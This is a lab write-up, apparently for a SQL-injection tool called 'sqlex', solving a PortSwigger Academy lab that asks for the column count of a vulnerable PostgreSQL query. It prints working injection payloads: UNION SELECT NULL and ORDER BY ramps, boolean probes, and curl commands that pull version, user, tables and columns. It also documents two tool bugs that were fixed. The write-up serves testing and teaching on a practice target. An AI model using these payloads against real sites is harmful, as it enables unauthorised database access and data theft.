# LAB-21 — PortSwigger Web Security Academy, UNION column count

**Target** `https://0a1a00b6042dbd6b82517a0d005e00fb.web-security-academy.net/filter?category=Gifts`
**Lab objective** — "This lab contains a SQL injection vulnerability in the product
category filter. The results from the query are returned in the application's response, so
you can use a UNION attack to retrieve data from other tables. The first step of such an
attack is to determine the number of columns that are being returned by the query. To
solve the lab, determine the number of columns returned by the query by performing a SQL
injection UNION attack that returns an additional row containing null values."
The instance handed out for this run is backed by **PostgreSQL 12.22**.
**Transcript** [`../transcripts/LAB-21-portswigger-union-columns.txt`](../transcripts/LAB-21-portswigger-union-columns.txt)
**Instance** ephemeral — Academy labs are torn down after a period of inactivity. This one
was torn down partway through a clean re-capture of the transcript, so
`LAB-21-...txt` is not a single run of the final build the way the other transcripts here
are: it is the actual sequence of runs made while the instance was live, in order, each
labelled with the code state it was made on. That sequence is also the evidence for the
two defects below, so little is lost. One run did not survive — the schema walk; where its
output is quoted below it is marked, and it is cross-checked against the hand-driven UNION
queries in [Ground truth](#ground-truth) rather than against a transcript.

This is the second live, internet-hosted target in the suite (after
[LAB-20](LAB-20.md)) and the first whose stated objective is a *property of the query*
rather than a value in the database. Nothing about it was known in advance, including the
DBMS.

It is also the lab that added `--union-cols` to the tool. Before it, `sqlex` had no way to
answer the question the lab asks: the techniques it offers — `B`, `E`, `T`, `O` — all read
data by inference and never need to know how wide the vulnerable `SELECT` is. That gap is
what the flag closes.

## The injection point

`/filter?category=<value>` is concatenated into a `WHERE` clause. `Gifts` is a real
category, so the true and false pages differ by the four products it holds. Baseline,
captured before the lab was solved:

| request | status | bytes |
| --- | --- | --- |
| `category=Gifts` | 200 | 5086 |
| `category=Gifts'` | 500 | 2525 |
| `category=Gifts'--` | 200 | 5085 |
| `category=Gifts' AND 1=1--` | 200 | 5093 |
| `category=Gifts' AND 1=2--` | 200 | 3990 |

A quote breaks the query, a comment repairs it, and the two conditions split the page by
1103 bytes. The application also **echoes the injected value back into the page body**,
escaped with named entities (`Gifts&apos; AND 1=1-- wXyW`) — which turns out to matter a
great deal, see [what this lab broke](#what-this-lab-broke).

## The run

```sh
sqlex -u ".../filter?category=Gifts" -b --flush-session -t B --threads 8 -v 3 \
      --union-cols --banner --current-user --current-db

sqlex -u ".../filter?category=Gifts" -b --threads 8 -D public --tables
sqlex -u ".../filter?category=Gifts" -b --threads 8 -D public -T products --columns --count
```

No `--dbms`, no `--string`, no prefix/suffix hints. `-t B` is not a hint either — the first
run in the transcript uses the default `BT` and reaches the same answer; boolean is pinned
afterwards only to keep the cost down while the same target is scanned repeatedly.

## Result

Run 4 in the transcript — detection, the column count, and identity:

```
[SUCCESS] 'category' is vulnerable
  Backend  : PostgreSQL
  Technique: boolean-based blind
  Title    : AND boolean-based blind - WHERE or HAVING clause
  Payload  : ' AND 08851=8851-- wXyW

  [PROBE] ' UNION SELECT NULL-- wXyW                     HTTP 500   5548 bytes  rejected (HTTP 500)
  [PROBE] ' UNION SELECT NULL,NULL-- wXyW                HTTP 500   5548 bytes  rejected (HTTP 500)
  [PROBE] ' UNION SELECT NULL,NULL,NULL-- wXyW           HTTP 200   8200 bytes  accepted
  [PROBE] ' ORDER BY 1-- wXyW                            HTTP 200   8124 bytes  accepted
  [PROBE] ' ORDER BY 2-- wXyW                            HTTP 200   8124 bytes  accepted
  [PROBE] ' ORDER BY 3-- wXyW                            HTTP 200   8124 bytes  accepted
  [PROBE] ' ORDER BY 4-- wXyW                            HTTP 500   5548 bytes  rejected (HTTP 500)
[INFO] query returns 3 columns
[INFO] confirmed by both ramps: UNION SELECT padding = 3, highest in-range ORDER BY ordinal = 3
[INFO] union payload: ' UNION SELECT NULL,NULL,NULL-- wXyW

[INFO] banner: 'P'
[INFO] current user: 'peter'
[INFO] current database: 'public'
```

That `'P'` is not a typo: it is [FIXES #22](../FIXES.md), still unfixed at that point. Run 5,
with the length fix in, reads the whole thing:

```
[INFO] banner: 'PostgreSQL 12.22 (Ubuntu 12.22-0ubuntu0.20.04.4) on x86_64-pc-linux-gnu, compiled by gcc (Ubuntu 9.4.0-1ubuntu1~20.04.2) 9.4.0, 64-bit'
[INFO] current user: 'peter'
[INFO] current database: 'public'
```

**Three columns**, and the payload that proves it —
`Gifts' UNION SELECT NULL,NULL,NULL--` — is exactly the one the lab asks for: a UNION that
returns an additional row containing null values.

### Why two ramps

`--union-cols` runs both of the standard column-count techniques and only calls the answer
confirmed when they agree:

- The **UNION ramp** widens `UNION SELECT NULL,NULL,…` until the query parses. The first
  width that parses is the count. This is the direct evidence — that payload is the one
  that actually returns the extra row, which is what the lab grades on.
- The **ORDER BY ramp** climbs ordinals until one is out of range. The last in-range
  ordinal is the count — provided one eventually *is* out of range; a ramp that accepts
  everything up to its ceiling has measured nothing, and says so instead of answering.

They fail differently, which is the whole point of running both. `ORDER BY` gets through
filters that block the word `UNION`; a back end that tolerates any ordinal misleads the
`ORDER BY` ramp while the `UNION` ramp stays honest. Here both say 3. A disagreement is
printed as a warning rather than averaged away, and `UNION` wins, because it is the ramp
whose payload returns data.

A probe is rejected on a status code the base request did not return, on a DBMS error
signature in the body, or — for targets that swallow their errors and answer 200 with an
empty result set — on resembling the known-false page rather than the known-true one. This
target uses the first of those: every wrong width is an HTTP 500.

### Three columns, eight columns

The count is a property of the **query**, not of the table behind it. `sqlex` enumerated
the table the query reads from — this is the run whose stdout was lost, so the block below
is quoted from the terminal rather than from the transcript, and every value in it is
confirmed independently in [Ground truth](#ground-truth):

```
[INFO] database 'public' tables:
  [1] products

[INFO] table 'public.products' columns:
  [1] id
  [2] category
  [3] name
  [4] rating
  [5] price
  [6] image
  [7] released
  [8] description
```

Eight columns in `products`, three projected by the `SELECT`. Anyone sizing a UNION
payload from the table definition would pad to the wrong width; the ramp measures what the
query actually returns.

`--count` on the same table reports 20 rows, which
`UNION SELECT NULL,COUNT(*)::text,NULL FROM products` confirms.

### A second backend, and what it changed

A count that is right on one target is not a working feature, so the same flag was pointed
at the local MySQL lab from [LAB-01](LAB-01.md), whose query is known exactly:

```sql
SELECT id,name,category,price FROM products WHERE id = <injection> AND released=1
```

Four columns, and two properties this target has that the Academy one does not: it
**swallows SQL errors** (a broken query returns HTTP 200 and an empty result set, not a
500), and the injection point is **followed by more of the statement**.

Both broke the first version of `--union-cols`, and both are now handled:

- **Errors that never surface.** Every wrong width answers 200, so status codes decide
  nothing. The probe falls back to the boolean reference pages from detection and rejects
  a width that resembles the known-false page — `rejected (false page)` in the transcript.
- **No comment terminator, and `ORDER BY` on an expression.** With the vector's own suffix
  (empty), `ORDER BY 16` lands inside the statement as
  `... WHERE id = 1 ORDER BY 16 AND released=1`, which MySQL parses as ordering by the
  boolean *expression* `16 AND released=1`. That is legal for every ordinal, so no ordinal
  is ever refused and the ramp runs to its ceiling. The first version reported that
  ceiling — `query returns 30 columns` — which is the worst possible answer: confident and
  invented. A ramp now only counts if it actually observed a boundary, and a run that
  observed none says so and names the likely reason:

```
[WARNING] --union-cols: no column count up to 30
[WARNING] every ORDER BY ordinal was accepted, so the ramp never found a boundary; the
          ordinal is probably being parsed as an expression, not a column position
[HINT] the confirmed vector ends with "", not a comment: the rest of the original
       statement still follows the injection point and no UNION will parse ahead of it.
       Retry with --suffix '-- ' (or '#').
```

Taking the hint gives the right answer, with the error-swallowing rejection mode visible:

```
  [PROBE]  UNION SELECT NULL--                  HTTP 200  181 bytes  rejected (false page)
  [PROBE]  UNION SELECT NULL,NULL--             HTTP 200  181 bytes  rejected (false page)
  [PROBE]  UNION SELECT NULL,NULL,NULL--        HTTP 200  181 bytes  rejected (false page)
  [PROBE]  UNION SELECT NULL,NULL,NULL,NULL--   HTTP 200  248 bytes  accepted
  [PROBE]  ORDER BY 1--                         HTTP 200  208 bytes  accepted
  [...]
  [PROBE]  ORDER BY 4--                         HTTP 200  208 bytes  accepted
  [PROBE]  ORDER BY 5--                         HTTP 200  181 bytes  rejected (false page)
[INFO] query returns 4 columns
[INFO] confirmed by both ramps: UNION SELECT padding = 4, highest in-range ORDER BY ordinal = 4
```

Four, as the source says. A third fix came out of the same run: the vector MySQL detection
settled on has an *empty* prefix, and the payload is concatenated straight onto the
parameter's value — so ` UNION SELECT` needed the leading space that a break-out like `' `
supplies for free, or `1` and `UNION` fused into the single token `1UNION`.

## Ground truth

There is no database console for a hosted lab, so the check is a UNION attack driven by
hand — the same technique the lab is teaching, used here as an independent oracle:

```sh
B=".../filter?category="

# the column count itself: only the 3-wide UNION parses
curl -s -o /dev/null -w '%{http_code}\n' "${B}Gifts'+UNION+SELECT+NULL--"              # 500
curl -s -o /dev/null -w '%{http_code}\n' "${B}Gifts'+UNION+SELECT+NULL,NULL--"         # 500
curl -s -o /dev/null -w '%{http_code}\n' "${B}Gifts'+UNION+SELECT+NULL,NULL,NULL--"    # 200
curl -s -o /dev/null -w '%{http_code}\n' "${B}Gifts'+UNION+SELECT+NULL,NULL,NULL,NULL--" # 500

# and the identity sqlex read blind
curl -s "${B}Gifts'+UNION+SELECT+NULL,version(),NULL--"
# PostgreSQL 12.22 (Ubuntu 12.22-0ubuntu0.20.04.4) on x86_64-pc-linux-gnu, compiled by
# gcc (Ubuntu 9.4.0-1ubuntu1~20.04.2) 9.4.0, 64-bit

curl -s "${B}Gifts'+UNION+SELECT+NULL,current_user||'+|+'||current_schema()||'+|+'||current_database(),NULL--"
# peter | public | academy_labs

curl -s "${B}Gifts'+UNION+SELECT+NULL,string_agg(tablename,',+'),NULL+FROM+pg_tables+WHERE+schemaname='public'--"
# products

curl -s "${B}Gifts'+UNION+SELECT+NULL,string_agg(column_name,',+'),NULL+FROM+information_schema.columns+WHERE+table_name='products'--"
# id, category, name, rating, price, image, released, description

curl -s "${B}Gifts'+UNION+SELECT+NULL,COUNT(*)::text,NULL+FROM+products--"
# 20
```

Every value agrees: the column count, the 134-character banner character for character,
the user, the single table, all eight of its column names and its 20 rows.

One naming note, not a disagreement: `sqlex` reports `public` as the current database
because its PostgreSQL payload is `CURRENT_SCHEMA()`. `current_database()` is
`academy_labs`. The schema is the right answer for the purpose — it is the name `-D`
takes, and passing `academy_labs` to `-D` would enumerate nothing. The same convention
appears in [LAB-10](LAB-10.md) and, as the schema owner, in [LAB-20](LAB-20.md).

## Solving the lab

The lab grades itself on the request being made, not on anything submitted afterwards:
issuing a `UNION` that returns an additional all-`NULL` row flips its status widget.

Order of events here, stated plainly: the widget flipped during the **manual ground-truth
walk** shown above, before `sqlex` was ever pointed at the target — establishing what the
right answer was meant trying the same widths by hand, and the 3-wide one solved the lab as
a side effect.

```sh
curl -s -G --data-urlencode "category=Gifts' UNION SELECT NULL,NULL,NULL--" "$B/filter" >/dev/null
curl -s "$B/" | grep -o 'widgetcontainer-lab-status is-solved'
```

```
widgetcontainer-lab-status is-solved
```

`sqlex` then fired the identical request as the third probe of its UNION ramp
(`' UNION SELECT NULL,NULL,NULL-- wXyW`, HTTP 200 above), so the tool's own run satisfies
the grading condition on its own — it simply could not flip a widget that was already
flipped. What it did not need in order to get there was a single extracted row: the
objective was the shape of the query, and the shape is what it measured.

That the lab was already solved is also why the byte counts in the run above (8124, 8200)
are larger than the pre-solve baseline table (5093, 5085): the solved page carries a
"Congratulations" banner. The split, and the count, are unaffected.

## Cost

Every row below is a `[STATS]` line in the transcript except the two marked, which were
observed in the terminal on the run that was lost.

| Run | Requests | Time |
| --- | --- | --- |
| Detection, broken build, falls through to time-based | 588 | 384.8s |
| Detection, broken build, boolean only — reports nothing | 459 | 271.7s |
| Detection + column count, after FIXES #21 | 146 | 52.8s |
| Detection + full banner + user + schema, after FIXES #22 | 1,036 | 123.5s |
| Tables in `public`, warm session *(observed, not in transcript)* | 86 | 23.4s |
| Columns + row count of `products`, warm session *(observed, not in transcript)* | 447 | 122.1s |

The two lines worth putting side by side are the first and third: the same target, the same
answer, 588 requests against 146. Reading the 134-character banner is what makes the fourth
row expensive — a bit per request, and inference does not care that the value is a version
string.

The column count itself is the cheap part of that: **7 requests**, three for the UNION
ramp and four for `ORDER BY`. Everything else is inference reading characters one bit at a
time. On a warm session — detection already recorded, so only the break-out is read back —
the whole answer cost 12 requests in 7.3s. (Observed in the terminal; that run is one of
the ones whose stdout did not survive the instance being torn down.) The same behaviour is
in the transcript on the local target, where run 7 answers in 37 requests from cold.

## What this lab broke

Two defects, both found here and fixed in the tree.

**[#21](../FIXES.md)** — *fingerprinting rejected every DBMS probe on a page that echoes
the payload.* Boolean detection found the split, confirmed it against five independent
arithmetic conditions, and then discarded the finding, because the DBMS fingerprint that
gates it could not match any back end. The run fell through to time-based blind, reported
a correct finding by a much slower route, and never said that boolean had been thrown
away:

```
  Technique: time-based blind
[STATS] 588 requests in 384.8s
```

The cause was the echo. `SameResponse` requires 0.98 similarity, the filtered page is only
663 characters, and the reflected payload is 23 to 43 of them — so the PostgreSQL probe
scored 0.972 against the true page and 0.956 against the false one, just under the floor.
`StripPayloadEcho` existed to remove exactly this, but built its escaped variants with
Go's `html.EscapeString`, which writes `&#39;`; the application writes `&apos;`, so nothing
matched. With named entities handled and the echo stripped before comparison, the same
probes score 1.000 and the run becomes:

```
  Technique: boolean-based blind
[STATS] 146 requests in 52.8s
```

**[#22](../FIXES.md)** — *any value longer than 99 characters was silently truncated.*
`FetchLength` probed one and two digits of the result length and assumed one digit when
neither matched. PostgreSQL's `version()` is 134 characters, so the length read as `1`:

```
[INFO] banner: 'P'                   <- 134 characters exist
[INFO] current user: 'peter'         <- 5 characters, unaffected
```

Short values were right, which is why no local lab caught it — none of them has a banner
over 100 characters. The probe now runs to four digits and reports a failure rather than
inventing a length.

`-v 3` was added in the course of finding the first of these. It narrates the boolean
phase — which payload split the page, and which of the three gates (split, confirmation,
fingerprint) rejected it:

```
  [BOOL]  AND 01953=1953           no-split         true=200/7012B false=200/7012B
  [BOOL] ' AND 09143=9143-- wXyW   split            Page Ratio
  [BOOL] ' AND 09143=9143-- wXyW   unfingerprinted  no DBMS probe rendered both the true and the false page
```

Without it the failure was invisible: the scan succeeded, by the wrong technique, seven
times slower, and said nothing about it.

## Why this lab is worth having

LAB-20 proved the tool could pull data off a live third-party target. This one proves
something narrower and more uncomfortable: that a target can be plainly injectable by
hand, and the tool can *see* the split, confirm it, and still discard it — quietly, while
appearing to succeed. The lab's own objective was met in seven requests. Finding out why
the surrounding run was seven times more expensive than it should have been took the
transcript, and then a new verbosity level to read it with.
